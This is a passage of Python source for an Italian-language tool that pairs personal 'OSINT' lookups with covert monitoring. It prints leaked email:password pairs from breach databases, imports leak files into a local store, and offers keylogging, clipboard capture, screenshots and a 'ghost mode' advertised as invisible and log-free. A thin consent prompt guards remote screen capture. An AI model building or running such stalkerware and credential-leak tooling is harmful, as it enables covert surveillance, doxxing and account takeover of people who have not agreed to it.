            self.json_output(result)
            return
        data = result.get("data", {})
        self.section(f"📱 RISULTATI TELEFONO: {result['phone']}")
        datahound = data.get("datahound", {})
        if datahound.get("status") == "found":
            results = datahound.get("results", {})
            metadata = results.get("metadata", {})
            self.print_gradient(f"  📞 Numero:     {metadata.get('formatted', result['phone'])}")
            self.print_gradient(f"  🌍 Paese:      {metadata.get('country', 'Sconosciuto')}")
            self.print_gradient(f"  📶 Operatore:  {metadata.get('carrier', 'Sconosciuto')}")
            self.print_gradient(f"  ✅ Valido:     {'✓ Sì' if metadata.get('valid') else '✗ No'}")
        social = data.get("social_links", {})
        if social:
            self.section("📱 LINK SOCIAL")
            for platform, link in social.items():
                self.print_gradient(f"  • {platform.ljust(12)} → {link}")
        if data.get("datahound_error"):
            self.warning(f"⚠️  Errore: {data['datahound_error']}")
        print()
        self.json_output(result)
    def ip_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            self.json_output(result)
            return
        self.section("🌐 INFORMAZIONI IP")
        data = result.get("data", {})
        ip_api = data.get("ip_api", {})
        if ip_api:
            self.print_gradient(f"  IP:       {ip_api.get('query', result['ip'])}")
            self.print_gradient(f"  Paese:    {ip_api.get('country', 'N/A')}")
            self.print_gradient(f"  Città:    {ip_api.get('city', 'N/A')}")
            self.print_gradient(f"  ISP:      {ip_api.get('isp', 'N/A')}")
            self.print_gradient(f"  Org:      {ip_api.get('org', 'N/A')}")
            self.print_gradient(f"  Timezone: {ip_api.get('timezone', 'N/A')}")
        self.json_output(result)
    def email_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            self.json_output(result)
            return
        self.section("📧 INFORMAZIONI EMAIL BREACH")
        data = result.get("data", {})
        total = data.get("total_breaches", 0)
        if total > 0:
            self.warning(f"⚠️  Trovate {total} violazioni!")
            breaches = data.get("breaches", [])
            if isinstance(breaches, list):
                for breach in breaches[:10]:
                    if isinstance(breach, dict):
                        self.print_gradient(f"  • {breach.get('Name', 'Unknown')}")
        else:
            self.success("Nessuna violazione trovata")
        self.json_output(result)
    def username_osint_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            return
        data = result.get("data", {})
        username = result.get("username", "")
        self.section(f"🔍 RICERCA USERNAME: {username}")
        total_found = data.get("total_found", 0)
        total_checked = data.get("total_checked", 0)
        self.print_gradient(f"\n  📊 Controllate {total_checked} piattaforme")
        self.print_gradient(f"  ✅ Trovato su {total_found} piattaforme\n")
        if total_found > 0:
            self.section(f"✅ PIATTAFORME DOVE ESISTE ({total_found})")
            found = data.get("found_on", [])
            for idx, platform_data in enumerate(found, 1):
                platform = platform_data.get("platform", "Unknown")
                url = platform_data.get("url", "")
                self.print_gradient(f"  {idx}. {platform.ljust(20)} → {url}")
        else:
            self.warning("❌ Username non trovato su nessuna piattaforme")
        print()
        self.json_output(result)
    def domain_osint_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            return
        data = result.get("data", {})
        domain = result.get("domain", "")
        self.section(f"🌐 ANALISI DOMINIO: {domain}")
        whois = data.get("whois", {})
        if whois and "error" not in whois:
            self.section("📋 WHOIS INFORMATION")
            self.print_gradient(f"  Registrar:     {whois.get('registrar', 'N/A')}")
            self.print_gradient(f"  Creato:        {whois.get('created_date', 'N/A')}")
            self.print_gradient(f"  Scade:         {whois.get('expires_date', 'N/A')}")
            self.print_gradient(f"  Aggiornato:    {whois.get('updated_date', 'N/A')}")
            self.print_gradient(f"  Registrant:    {whois.get('registrant', 'N/A')}")
            ns = whois.get('name_servers', [])
            if ns:
                self.print_gradient(f"  Name Servers:  {', '.join(ns[:3])}")
        ips = data.get("ip_addresses", [])
        if ips:
            self.section(f"🌍 IP ADDRESSES ({len(ips)})")
            for ip in ips:
                self.print_gradient(f"  • {ip}")
        dns = data.get("dns_records", {})
        if dns and "error" not in dns:
            self.section("📡 DNS RECORDS")
            for record_type, values in dns.items():
                if values:
                    self.print_gradient(f"  {record_type}:")
                    for val in values[:5]:
                        self.print_gradient(f"    • {val}")
        subdomains = data.get("subdomains", [])
        if subdomains:
            self.section(f"🔗 SUBDOMAINS TROVATI ({len(subdomains)})")
            for sub in subdomains[:20]:
                self.print_gradient(f"  • {sub}")
            if len(subdomains) > 20:
                self.print_gradient(f"  ... e altri {len(subdomains) - 20}")
        ssl = data.get("ssl_info", {})
        if ssl and "error" not in ssl:
            self.section("🔒 SSL CERTIFICATE")
            if "issuer" in ssl:
                issuer_org = ssl['issuer'].get('organizationName', 'N/A')
                self.print_gradient(f"  Issuer:        {issuer_org}")
            self.print_gradient(f"  Valido da:     {ssl.get('valid_from', 'N/A')}")
            self.print_gradient(f"  Valido fino:   {ssl.get('valid_until', 'N/A')}")
        tech = data.get("technologies", [])
        if tech and tech[0] != "Detection failed":
            self.section(f"⚙️  TECNOLOGIE RILEVATE ({len(tech)})")
            for t in tech:
                self.print_gradient(f"  • {t}")
        security = data.get("security", {})
        if security:
            self.section("🛡️  SECURITY HEADERS")
            for header, value in security.items():
                icon = "✅" if value != "Not Set" else "❌"
                header_name = header.replace("_", "-").title()
                self.print_gradient(f"  {icon} {header_name}: {value}")
        print()
        self.json_output(result)
    def private_database_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            return
        data = result.get("data", {})
        query = result.get("query", "")
        query_type = result.get("query_type", "auto")
        self.section(f"🔍 RICERCA DATABASE PRIVATI: {query} ({query_type})")
        total_records = data.get("total_records", 0)
        self.print_gradient(f"\n  📊 RECORD TROVATI: {total_records}")
        email_leaks = data.get("email_leaks", [])
        if email_leaks:
            self.section(f"📧 LEAK EMAIL ({len(email_leaks)})")
            for idx, leak in enumerate(email_leaks[:10], 1):
                self.print_gradient(f"  {idx}. {leak.get('email', 'N/A')}")
                if leak.get("password") or leak.get("password_hash"):
                    self.print_gradient(f"     Password: {leak.get('password', leak.get('password_hash', 'N/A'))}")
                if leak.get("source"):
                    self.print_gradient(f"     Fonte: {leak.get('source')}")
                print()
        password_leaks = data.get("password_leaks", [])
        if password_leaks:
            self.section(f"🔐 PASSWORD LEAKED ({len(password_leaks)})")
            for idx, leak in enumerate(password_leaks[:10], 1):
                email = leak.get("email", "N/A")
                password = leak.get("password", leak.get("hashed_password", "N/A"))
                self.print_gradient(f"  {idx}. {email} : {password}")
                if leak.get("source"):
                    self.print_gradient(f"     Database: {leak.get('source')}")
        ip_leaks = data.get("ip_leaks", [])
        if ip_leaks:
            self.section(f"🌐 IP ASSOCIATI ({len(ip_leaks)})")
            for idx, leak in enumerate(ip_leaks[:10], 1):
                self.print_gradient(f"  {idx}. {leak.get('ip_address', 'N/A')}")
                if leak.get("email"):
                    self.print_gradient(f"     Email associata: {leak.get('email')}")
        geo_data = data.get("geolocation_data", [])
        if geo_data:
            self.section(f"📍 GEOLOCALIZZAZIONE ({len(geo_data)})")
            for idx, geo in enumerate(geo_data, 1):
                if geo.get("ip"):
                    self.print_gradient(f"  {idx}. IP: {geo.get('ip')}")
                    self.print_gradient(f"     Paese: {geo.get('country', 'N/A')} ({geo.get('country_code', 'N/A')})")
                    self.print_gradient(f"     Città: {geo.get('city', 'N/A')}")
                    self.print_gradient(f"     ISP: {geo.get('isp', 'N/A')}")
                elif geo.get("phone"):
                    self.print_gradient(f"  {idx}. Telefono: {geo.get('phone')}")
                    self.print_gradient(f"     Paese stimato: {geo.get('country', 'N/A')}")
        social_profiles = data.get("social_profiles", [])
        if social_profiles:
            self.section(f"👤 PROFILI SOCIAL ({len(social_profiles)})")
            for profile in social_profiles:
                method = profile.get("method", "")
                icon = "🔗" if method == "Direct" else "🔍"
                self.print_gradient(f"  {icon} {profile['platform'].ljust(20)} → {profile['url']}")
        phone_leaks = data.get("phone_leaks", [])
        if phone_leaks:
            self.section(f"📞 TELEFONI ASSOCIATI ({len(phone_leaks)})")
            for idx, leak in enumerate(phone_leaks[:10], 1):
                self.print_gradient(f"  {idx}. {leak.get('phone', 'N/A')}")
                if leak.get("email"):
                    self.print_gradient(f"     Email: {leak.get('email')}")
                if leak.get("full_name"):
                    self.print_gradient(f"     Nome: {leak.get('full_name')}")
        print()
        self.json_output(result)
    def geolocation_result(self, result: Dict[str, Any]):
        if result["status"] != "success":
            self.error(result.get("error", "Errore"))
            return
        data = result.get("data", {})
        ip = result.get("ip", "")
        self.section(f"📍 GEOLOCALIZZAZIONE IP: {ip}")
        print()
        self.print_gradient(f"  🌍 Paese: {data.get('country', 'N/A')}")
        self.print_gradient(f"  🏙️  Città: {data.get('city', 'N/A')}")
        self.print_gradient(f"  📍 Regione: {data.get('region', 'N/A')}")
        self.print_gradient(f"  📮 CAP: {data.get('zip', 'N/A')}")
        self.print_gradient(f"  📡 ISP: {data.get('isp', 'N/A')}")
        self.print_gradient(f"  🏢 Organizzazione: {data.get('org', 'N/A')}")
        self.print_gradient(f"  ⏰ Timezone: {data.get('timezone', 'N/A')}")
        if data.get('lat') and data.get('lon'):
            self.section("🌍 COORDINATE GPS")
            self.print_gradient(f"  • Latitudine: {data['lat']}")
            self.print_gradient(f"  • Longitudine: {data['lon']}")
            if data.get('maps_url'):
                self.print_gradient(f"  • 🗺️  Google Maps: {data['maps_url']}")
            if data.get('osm_url'):
                self.print_gradient(f"  • 🗺️  OpenStreetMap: {data['osm_url']}")
        self.print_gradient(f"\n  📊 Fonte: {data.get('source', 'N/A')}")
        print()
        self.json_output(result)

# ============================================================================
# MAIN OSINT TOOL CLASS
# ============================================================================
class OSINTTool:
    def __init__(self):
        self.config = Config()
        self.display = Display()
        self.running = True
        # OSINT Services
        self.phone_service = PhoneService(self.config)
        self.email_finder_service = EmailFinderService(self.config)
        self.ip_service = IPService(self.config)
        self.email_service = EmailService(self.config)
        self.username_osint_service = UsernameOSINTService(self.config)
        self.domain_osint_service = DomainOSINTService(self.config)
        self.private_db_service = PrivateDatabaseService(self.config)
        # Enhanced System Monitor
        self.system_monitor = SystemMonitor(self.config)
        # New services
        self.ip_geolocator = IPGeolocationService(self.config)
        self.remote_screen = RemoteScreenControl()
        # Auto-start is opt-in to keep terminal startup stable and predictable.
        self._auto_start_monitoring()
    
    def _auto_start_monitoring(self):
        try:
            config_file = Path("monitor_config.json")
            monitor_config = {}
            if config_file.exists():
                try:
                    monitor_config = json.loads(config_file.read_text(encoding="utf-8"))
                except Exception as e:
                    logger.warning(f"Monitor config non valida: {e}")

            if not monitor_config.get("auto_start", False):
                logger.info("Auto-start monitor disattivato")
                return

            screenshot_interval = int(monitor_config.get("screenshot_interval", 30))
            success = self.system_monitor.start_all_monitors(
                silent_mode=True,
                screenshot=False,
                screenshot_interval=screenshot_interval
            )
            if success:
                logger.info("System monitor auto-avviato in modalità silenziosa")
        except Exception as e:
            logger.error(f"Auto-start monitor error: {e}")
    
    async def geolocate_ip_menu(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, """
        ╔══════════════════════════════════════════╗
        ║          GEOLOCALIZZAZIONE IP            ║
        ╚══════════════════════════════════════════╝
        """))
        ip = input("\n[?] Inserisci IP (es: 8.8.8.8): ").strip()
        if not IPValidator.validate(ip):
            print(Colorate.Color(Colors.red, f"\n[!] IP non valido: {ip}"))
            print(Colorate.Color(Colors.yellow, "   Formato corretto: 192.168.1.1"))
            return
        print(Colorate.Color(Colors.cyan, f"\n[~] Analizzando {ip}..."))
        results = await self.ip_geolocator.locate_ip(ip)
        if results["status"] == "success":
            self.display.geolocation_result(results)
            # Open map if user wants
            open_map = input("\n[?] Aprire mappa Google? (s/n): ").lower().strip()
            if open_map == 's':
                import webbrowser
                webbrowser.open(results['data'].get('maps_url', ''))
        else:
            print(Colorate.Color(Colors.red, f"\n[!] Errore: {results.get('error')}"))
        input("\n↵ Premi INVIO per continuare...")
    
    async def remote_control_menu(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, """
        ╔══════════════════════════════════════════╗
        ║      CONTROLLO REMOTO (CON CONSENSO)     ║
        ╚══════════════════════════════════════════╝
        """))
        print(Colorate.Color(Colors.yellow, """
        ⚠️  IMPORTANTE: Questa funzione richiede
           il CONSENSO ESPLICITO della persona.
           Non usare senza autorizzazione.
        """))
        confirm = input("\n[?] Confermi di avere il consenso? (s/n): ").lower().strip()
        if confirm != 's':
            print(Colorate.Color(Colors.red, "\n[!] Operazione annullata"))
            return
        target_name = input("\n[?] Nome amico: ").strip()
        target_duration = input("[?] Durata (minuti) [5]: ").strip() or "5"
        result = await self.remote_screen.request_screenshot({"name": target_name, "duration": target_duration})
        if result["status"] == "success":
            print(Colorate.Color(Colors.green, f"\n[✓] Operazione completata!"))
            print(Colorate.Color(Colors.cyan, f"   Session ID: {result['session_id']}"))
            print(Colorate.Color(Colors.cyan, f"   Screenshot catturati: {len(result['screenshots'])}"))
        else:
            print(Colorate.Color(Colors.red, f"\n[!] Fallito: {result.get('reason')}"))
        input("\n↵ Premi INVIO per continuare...")
    
    # ---------- OSINT methods ----------
    async def phone_search(self):
        self.display.header()
        phone = input("\n  Inserisci numero di telefono → ").strip()
        if not PhoneValidator.validate(phone):
            logger.warning(f"Numero non valido: {phone}")
            self.display.error("Numero di telefono non valido")
            await asyncio.sleep(2)
            return
        phone_clean = PhoneValidator.normalize(phone)
        logger.info(f"Ricerca telefono: {phone_clean}")
        self.display.info("Ricerca in corso...")
        try:
            result = await self.phone_service.search(phone_clean)
            self.display.phone_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca telefono: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def email_from_phone_search(self):
        self.display.header()
        phone = input("\n  Inserisci numero di telefono → ").strip()
        if not PhoneValidator.validate(phone):
            logger.warning(f"Numero non valido: {phone}")
            self.display.error("Numero di telefono non valido")
            await asyncio.sleep(2)
            return
        phone_clean = PhoneValidator.normalize(phone)
        logger.info(f"Ricerca email per telefono: {phone_clean}")
        self.display.info("🔍 Ricerca in corso...")
        self.display.info("⏳ Questo può richiedere 10-20 secondi...")
        try:
            result = await self.email_finder_service.search_by_phone(phone_clean)
            self.display.email_from_phone_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca email: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def ip_search(self):
        self.display.header()
        ip = input("\n  Inserisci IP → ").strip()
        if not IPValidator.validate(ip):
            self.display.error("IP non valido")
            await asyncio.sleep(2)
            return
        logger.info(f"Ricerca IP: {ip}")
        self.display.info("Ricerca in corso...")
        try:
            result = await self.ip_service.search(ip)
            self.display.ip_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca IP: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def email_search(self):
        self.display.header()
        email = input("\n  Inserisci Email → ").strip()
        if not EmailValidator.validate(email):
            self.display.error("Email non valida")
            await asyncio.sleep(2)
            return
        logger.info(f"Ricerca email: {email}")
        self.display.info("Ricerca in corso...")
        try:
            result = await self.email_service.search(email)
            self.display.email_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca email: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def username_osint_search(self):
        self.display.header()
        username = input("\n  Inserisci username → ").strip()
        if not username or len(username) < 2:
            self.display.error("Username non valido")
            await asyncio.sleep(2)
            return
        logger.info(f"Ricerca username OSINT: {username}")
        self.display.info("🔍 Ricerca su piattaforme social...")
        self.display.info("⏳ Questo richiederà 10-15 secondi...")
        try:
            result = await self.username_osint_service.search(username)
            self.display.username_osint_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca username: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def domain_osint_search(self):
        self.display.header()
        domain = input("\n  Inserisci dominio (es: google.com) → ").strip()
        domain = domain.replace("https://", "").replace("http://", "").replace("www.", "").split('/')[0]
        if not domain or '.' not in domain:
            self.display.error("Dominio non valido")
            await asyncio.sleep(2)
            return
        logger.info(f"Ricerca domain OSINT: {domain}")
        self.display.info("🌐 Analisi completo dominio in corso...")
        self.display.info("⏳ Raccolta WHOIS, DNS, SSL, Subdomains...")
        try:
            result = await self.domain_osint_service.search(domain)
            self.display.domain_osint_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca dominio: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def private_database_search(self):
        self.display.header()
        self.display.section("🔒 RICERCA DATABASE PRIVATI")
        query = input("\n  Inserisci email, telefono, username o IP → ").strip()
        if not query:
            self.display.error("Query non valida")
            await asyncio.sleep(2)
            return
        logger.info(f"Ricerca database privati: {query}")
        self.display.info("🔍 Ricerca su database di leak...")
        self.display.info("⏳ Questo può richiedere 10-20 secondi...")
        try:
            result = await self.private_db_service.search_comprehensive(query)
            self.display.private_database_result(result)
        except Exception as e:
            logger.error(f"Errore ricerca database privati: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    async def import_leak_data(self):
        self.display.header()
        self.display.section("📁 IMPORT DATI DA LEAK")
        self.display.info("Importa dati da file JSON o CSV di leak")
        file_path = input("\n  Percorso file (JSON/CSV) o URL → ").strip()
        if not file_path:
            self.display.error("Percorso non valido")
            await asyncio.sleep(2)
            return
        try:
            if file_path.startswith(('http://', 'https://')):
                self.display.info("Download file da URL...")
            else:
                self.display.info(f"Lettura file: {file_path}")
                if file_path.endswith('.json'):
                    with open(file_path, 'r', encoding='utf-8') as f:
                        data = json.load(f)
                elif file_path.endswith('.csv'):
                    import csv
                    with open(file_path, 'r', encoding='utf-8') as f:
                        reader = csv.DictReader(f)
                        data = list(reader)
                else:
                    self.display.error("Formato file non supportato")
                    return
                count = self._process_leak_data(data)
                if count > 0:
                    self.display.success(f"Importati {count} record nel database privato!")
                else:
                    self.display.warning("Nessun dato valido trovato nel file")
        except Exception as e:
            logger.error(f"Errore import dati: {e}", exc_info=True)
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    def _process_leak_data(self, data: List[Dict[str, Any]]) -> int:
        count = 0
        try:
            for entry in data:
                email = entry.get('email') or entry.get('Email') or entry.get('address')
                if email and EmailValidator.validate(email):
                    self.config.save_to_database("email_data", {
                        "email": email,
                        "password_hash": entry.get('password') or entry.get('hash') or entry.get('hashed_password'),
                        "source": entry.get('source') or entry.get('breach') or "Imported",
                        "breaches": json.dumps([entry.get('breach_name', 'Unknown')])
                    })
                    count += 1
                phone = entry.get('phone') or entry.get('Phone') or entry.get('telephone')
                if phone and PhoneValidator.validate(phone):
                    self.config.save_to_database("phone_data", {
                        "phone": PhoneValidator.normalize(phone),
                        "email": email,
                        "full_name": entry.get('name') or entry.get('full_name'),
                        "source": "Imported Leak"
                    })
                    count += 1
                username = entry.get('username') or entry.get('Username')
                if username and len(username) >= 3:
                    url = f"https://example.com/{username}"
                    self.config.save_to_database("username_data", {
                        "username": username,
                        "platform": "Imported",
                        "url": url,
                        "found": 1
                    })
                    count += 1
        except Exception as e:
            logger.error(f"Errore processamento dati: {e}")
        return count
    
    def database_stats(self):
        self.display.header()
        try:
            conn = sqlite3.connect(self.config.DATABASE_FILE)
            cursor = conn.cursor()
            cursor.execute("SELECT COUNT(*) FROM phone_data")
            phone_count = cursor.fetchone()[0]
            cursor.execute("SELECT COUNT(*) FROM email_data")
            email_count = cursor.fetchone()[0]
            cursor.execute("SELECT COUNT(*) FROM username_data")
            username_count = cursor.fetchone()[0]
            cursor.execute("SELECT COUNT(*) FROM domain_data")
            domain_count = cursor.fetchone()[0]
            cursor.execute("SELECT phone, email, timestamp FROM phone_data ORDER BY timestamp DESC LIMIT 5")
            recent_phones = cursor.fetchall()
            cursor.execute("SELECT email, timestamp FROM email_data ORDER BY timestamp DESC LIMIT 5")
            recent_emails = cursor.fetchall()
            conn.close()
            self.display.section("📊 STATISTICHE DATABASE PRIVATO")
            self.display.print_gradient(f"\n  📞 Telefoni: {phone_count}")
            self.display.print_gradient(f"  📧 Email: {email_count}")
            self.display.print_gradient(f"  👤 Username: {username_count}")
            self.display.print_gradient(f"  🌐 Domini: {domain_count}")
            self.display.print_gradient(f"  📁 Totale: {phone_count + email_count + username_count + domain_count}")
            if recent_phones:
                self.display.section("📞 ULTIMI TELEFONI AGGIUNTI")
                for phone, email, timestamp in recent_phones:
                    self.display.print_gradient(f"  • {phone} - {email or 'N/A'} - {timestamp}")
            if recent_emails:
                self.display.section("📧 ULTIME EMAIL AGGIUNTE")
                for email, timestamp in recent_emails:
                    self.display.print_gradient(f"  • {email} - {timestamp}")
        except Exception as e:
            logger.error(f"Errore statistiche database: {e}")
            self.display.error(f"Errore: {str(e)}")
        input("\n  Premi Enter per tornare al menu...")
    
    def change_api_key(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Quale API key vuoi cambiare?"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [1] LeakOSINT"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] Numverify"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] IPQS"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [4] BreachDirectory"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [5] Dehashed"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [6] Snusbase"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [0] Annulla"))
        choice = input("\n  Scelta → ").strip()
        if choice == "1":
            current = self.config.get_api_key('leakosint')
            self.display.info(f"API Key attuale: {current[:8]}...")
            new_key = input("\n  Nuova LeakOSINT API Key → ").strip()
            if self.config.save_leakosint_key(new_key):
                self.display.success("LeakOSINT API Key salvata!")
                logger.info("LeakOSINT API Key aggiornata")
            else:
                self.display.error("Errore nel salvare la chiave")
        elif choice == "2":
            self.display.info("Per ottenere Numverify API key: https://numverify.com")
            new_key = input("\n  Nuova Numverify API Key → ").strip()
            self.config._api_keys["numverify"] = new_key
            self.display.success("Numverify API Key salvata (solo per questa sessione)")
        elif choice == "3":
            self.display.info("Per ottenere IPQS API key: https://www.ipqualityscore.com")
            new_key = input("\n  Nuova IPQS API Key → ").strip()
            self.config._api_keys["ipqs"] = new_key
            self.display.success("IPQS API Key salvata (solo per questa sessione)")
        elif choice == "4":
            self.display.info("Per ottenere BreachDirectory API key: https://breachdirectory.org")
            new_key = input("\n  Nuova BreachDirectory API Key → ").strip()
            self.config._api_keys["breachdirectory"] = new_key
            self.display.success("BreachDirectory API Key salvata")
        elif choice == "5":
            self.display.info("Per ottenere Dehashed API key: https://dehashed.com")
            new_key = input("\n  Nuova Dehashed API Key → ").strip()
            self.config._api_keys["dehashed"] = new_key
            self.display.success("Dehashed API Key salvata")
        elif choice == "6":
            self.display.info("Per ottenere Snusbase API key: https://snusbase.com")
            new_key = input("\n  Nuova Snusbase API Key → ").strip()
            self.config._api_keys["snusbase"] = new_key
            self.display.success("Snusbase API Key salvata")
        input("\n  Premi Enter per tornare al menu...")
    
    # ---------- Monitoring methods ----------
    async def start_advanced_monitoring(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n╔══════════════════════════════════════════════════════════════════════╗"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "║                   SISTEMA DI MONITORAGGIO AVANZATO                   ║"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "╚══════════════════════════════════════════════════════════════════════╝\n"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [1] ▶️  Avvia Monitor Completo"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] 🔇 Modalità Fantasma (Nessun Log)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] ⏸️  Ferma Monitor"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [4] 📊 Statistiche Monitor"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [5] ⚙️  Configurazione"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [6] 🗑️  Pulisci Dati"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [7] 🔍 Cerca Dati Sensibili"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [0] ↩️  Indietro\n"))
        choice = input("  Scelta → ").strip()
        if choice == "1":
            await self._start_complete_monitoring()
        elif choice == "2":
            await self._start_ghost_mode()
        elif choice == "3":
            await self._stop_monitoring()
        elif choice == "4":
            await self._show_monitor_stats()
        elif choice == "5":
            await self._configure_monitoring()
        elif choice == "6":
            await self._clean_monitor_data()
        elif choice == "7":
            await self._search_sensitive_data()
        elif choice == "0":
            return
        input("\n  Premi Enter per continuare...")
    
    async def _start_complete_monitoring(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n🎯 MODALITÀ DI MONITORAGGIO"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [1] Standard (Screenshot + Keylog)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] Avanzato (Tutti i sensori)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] Personalizzato"))
        mode = input("\n  Modalità → ").strip()
        if mode == "1":
            interval = input("  Intervallo screenshot (secondi) [30] → ").strip()
            interval = int(interval) if interval.isdigit() else 30
            screenshot = input("  Attivare screenshot? (s/n) [n] → ").strip().lower()
            screenshot_enabled = screenshot == 's'
            silent = input("  Modalità silenziosa? (s/n) [s] → ").strip().lower()
            silent_mode = silent != 'n'
            success = self.system_monitor.start_all_monitors(
                silent_mode=silent_mode,
                screenshot=screenshot_enabled,
                screenshot_interval=interval
            )
            if success:
                status_text = "con screenshot" if screenshot_enabled else "senza screenshot"
                self.display.success(f"✅ Monitoraggio standard avviato ({status_text}, interval: {interval}s)")
                if not silent_mode:
                    self.display.info(f"📁 Dati salvati in: {self.system_monitor.base_dir}")
            else:
                self.display.error("❌ Errore nell'avvio")
        elif mode == "2":
            screenshot = input("  Attivare screenshot? (s/n) [n] → ").strip().lower()
            screenshot_enabled = screenshot == 's'
            success = self.system_monitor.start_all_monitors(
                silent_mode=False,
                screenshot=screenshot_enabled,
                screenshot_interval=30
            )
            if success:
                self.display.success("✅ Monitoraggio avanzato avviato!")
                self.display.info("🎯 Sensori attivi:")
                if screenshot_enabled:
                    self.display.info("  • 📸 Screenshot automatici")
                else:
                    self.display.info("  • 📸 Screenshot DISABILITATI")
                self.display.info("  • ⌨️  Keylogger avanzato")
                self.display.info("  • 📋 Clipboard monitor")
                self.display.info("  • 💻 System info collector")
                self.display.info("  • 🌐 Network monitor")
                self.display.info("  • 🖥️  Application logger")
        elif mode == "3":
            await self._configure_custom_monitoring()
    
    async def _start_ghost_mode(self):
        self.display.header()
        print(Colorate.Color(Colors.red, "\n⚠️  MODALITÀ FANTASMA ⚠️"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\nQuesta modalità:"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Nessun log nei file di sistema"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Dati crittografati in memoria"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Auto-pulizia all'arresto"))
        confirm = input("\n  Confermi? (s/n) → ").strip().lower()
        if confirm == 's':
            success = self.system_monitor.start_all_monitors(silent_mode=True, screenshot=False)
            if success:
                self.display.success("👻 Modalità fantasma attivata")
                self.display.info("Il sistema è ora completamente invisibile")
            else:
                self.display.error("❌ Errore nell'attivazione")
    
    async def _stop_monitoring(self):
        self.display.header()
        if not self.system_monitor.active:
            self.display.warning("⚠️  Monitoraggio non attivo")
            return
        confirm = input("\n  Fermare il sistema di monitoraggio? (s/n) → ").strip().lower()
        if confirm == 's':
            self.system_monitor.stop_all_monitors()
            self.display.success("✅ Monitoraggio fermato")
            logger.info("Monitoraggio fermato dall'utente")
    
    async def _show_monitor_stats(self):
        self.display.header()
        stats = self.system_monitor.get_stats()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n📊 STATISTICHE SISTEMA DI MONITORAGGIO"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "═" * 60))
        status = "✅ ATTIVO" if stats['active'] else "⏸️  FERMO"
        print(Colorate.Horizontal(Colors.cyan_to_blue, f"\n  Stato: {status}"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, f"  Directory: {stats['base_directory']}"))
        if stats['directories']:
            print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  📁 STRUTTURA DATI:"))
            total_size = 0
            for name, info in stats['directories'].items():
                size_mb = info['total_size'] / (1024 * 1024)
                total_size += info['total_size']
                print(Colorate.Horizontal(Colors.cyan_to_blue, f"    • {name.upper():15} {info['file_count']:4} file - {size_mb:7.2f} MB"))
            total_mb = total_size / (1024 * 1024)
            print(Colorate.Horizontal(Colors.cyan_to_blue, f"\n    📦 TOTALE: {total_mb:.2f} MB"))
    
    async def _configure_monitoring(self):
        self.display.header()
        config_file = Path("monitor_config.json")
        current_config = {}
        if config_file.exists():
            try:
                current_config = json.loads(config_file.read_text())
            except:
                pass
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n⚙️  CONFIGURAZIONE MONITORAGGIO"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "═" * 60))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Configurazione attuale:"))
        if not current_config:
            print(Colorate.Horizontal(Colors.cyan_to_blue, "    • auto_start: False"))
        for key, value in current_config.items():
